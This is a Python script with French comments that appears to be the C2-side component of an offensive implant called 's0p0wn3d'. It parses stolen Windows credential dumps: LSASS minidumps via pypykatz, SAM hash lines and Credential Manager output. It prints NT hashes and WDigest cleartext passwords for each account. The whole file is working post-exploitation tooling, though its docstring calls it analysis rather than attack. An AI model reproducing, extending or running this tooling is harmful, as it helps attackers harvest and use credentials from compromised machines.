#!/usr/bin/env python3
"""Parse un dump de credentials produit par l'implant s0p0wn3d.

Trois modes, alignes sur les modes de l'implant :
    classic : dump LSASS (MiniDumpWriteDump) -> pypykatz
    stealth : fichier texte user:RID:LM:NT produit par l'implant (SAM registre)
    list    : JSON produit par CredEnumerate (Credential Manager)

pypykatz est utilise UNIQUEMENT ici, cote C2, hors ligne. Il n'est jamais
embarque dans l'implant : c'est un outil d'analyse, pas d'attaque.
"""
import argparse
import json
import sys
from pathlib import Path


def parse_classic(path: Path) -> int:
    """Parse un minidump LSASS via pypykatz."""
    try:
        from pypykatz.pypykatz import pypykatz
    except ImportError:
        print("[-] pypykatz non installe. pip install pypykatz", file=sys.stderr)
        return 2

    try:
        mimi = pypykatz.parse_minidump_file(str(path))
    except Exception as e:
        print(f"[-] Echec parsing minidump : {e}", file=sys.stderr)
        return 1

    found = 0
    for luid, logon in mimi.logon_sessions.items():
        username = logon.username or "<unknown>"
        domain = logon.domainname or "."
        for cred in (logon.msv1_0.credentials if logon.msv1_0 else []):
            if cred.NThash:
                print(f"{domain}\\{username}:{cred.NThash.hex()}")
                found += 1
        # WDigest / Kerberos / DPAPI : optionnel, on affiche si dispo
        if logon.wdigest and logon.wdigest.creds:
            for wd in logon.wdigest.creds:
                if wd.password:
                    print(f"[wdigest] {domain}\\{username}:{wd.password}")
                    found += 1

    if found == 0:
        print("[!] Aucun credential extrait (dump vide ou protege ?)")
        return 1
    print(f"[+] {found} credential(s) extrait(s)", file=sys.stderr)
    return 0


def parse_stealth(path: Path) -> int:
    """Parse le fichier texte user:RID:LM:NT produit par le mode stealth.

    Format attendu (une ligne par compte) :
        username:RID:LM_hash_hex:NT_hash_hex
    """
    lines = path.read_text().splitlines()
    if not lines:
        print("[-] Fichier vide.", file=sys.stderr)
        return 1

    found = 0
    for line in lines:
        line = line.strip()
        if not line or line.startswith("#"):
            continue
        parts = line.split(":")
        if len(parts) != 4:
            print(f"[!] Ligne malformee : {line}", file=sys.stderr)
            continue
        user, rid, lm, nt = parts
        print(f"{user} (RID {rid}): NT={nt}")
        found += 1

    if found == 0:
        print("[-] Aucun compte extrait.", file=sys.stderr)
        return 1
    print(f"[+] {found} compte(s) extrait(s)", file=sys.stderr)
    return 0


def parse_list(path: Path) -> int:
    """Affiche le resultat de CredEnumerate (format texte ou JSON)."""
    text = path.read_text()
    if not text.strip():
        print("[!] Aucun credential dans le Credential Manager.")
        return 1

    # Le mode list renvoie du texte libre (target=... user=... blob=...).
    print(text)
    return 0


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("path", type=Path, help="Chemin du dump")
    parser.add_argument("--mode", choices=["classic", "stealth", "list"],
                        default="classic")
    args = parser.parse_args()

    if not args.path.is_file():
        print(f"[-] Fichier introuvable : {args.path}", file=sys.stderr)
        return 2

    if args.mode == "classic":
        return parse_classic(args.path)
    if args.mode == "stealth":
        return parse_stealth(args.path)
    if args.mode == "list":
        return parse_list(args.path)
    return 2


if __name__ == "__main__":
    sys.exit(main())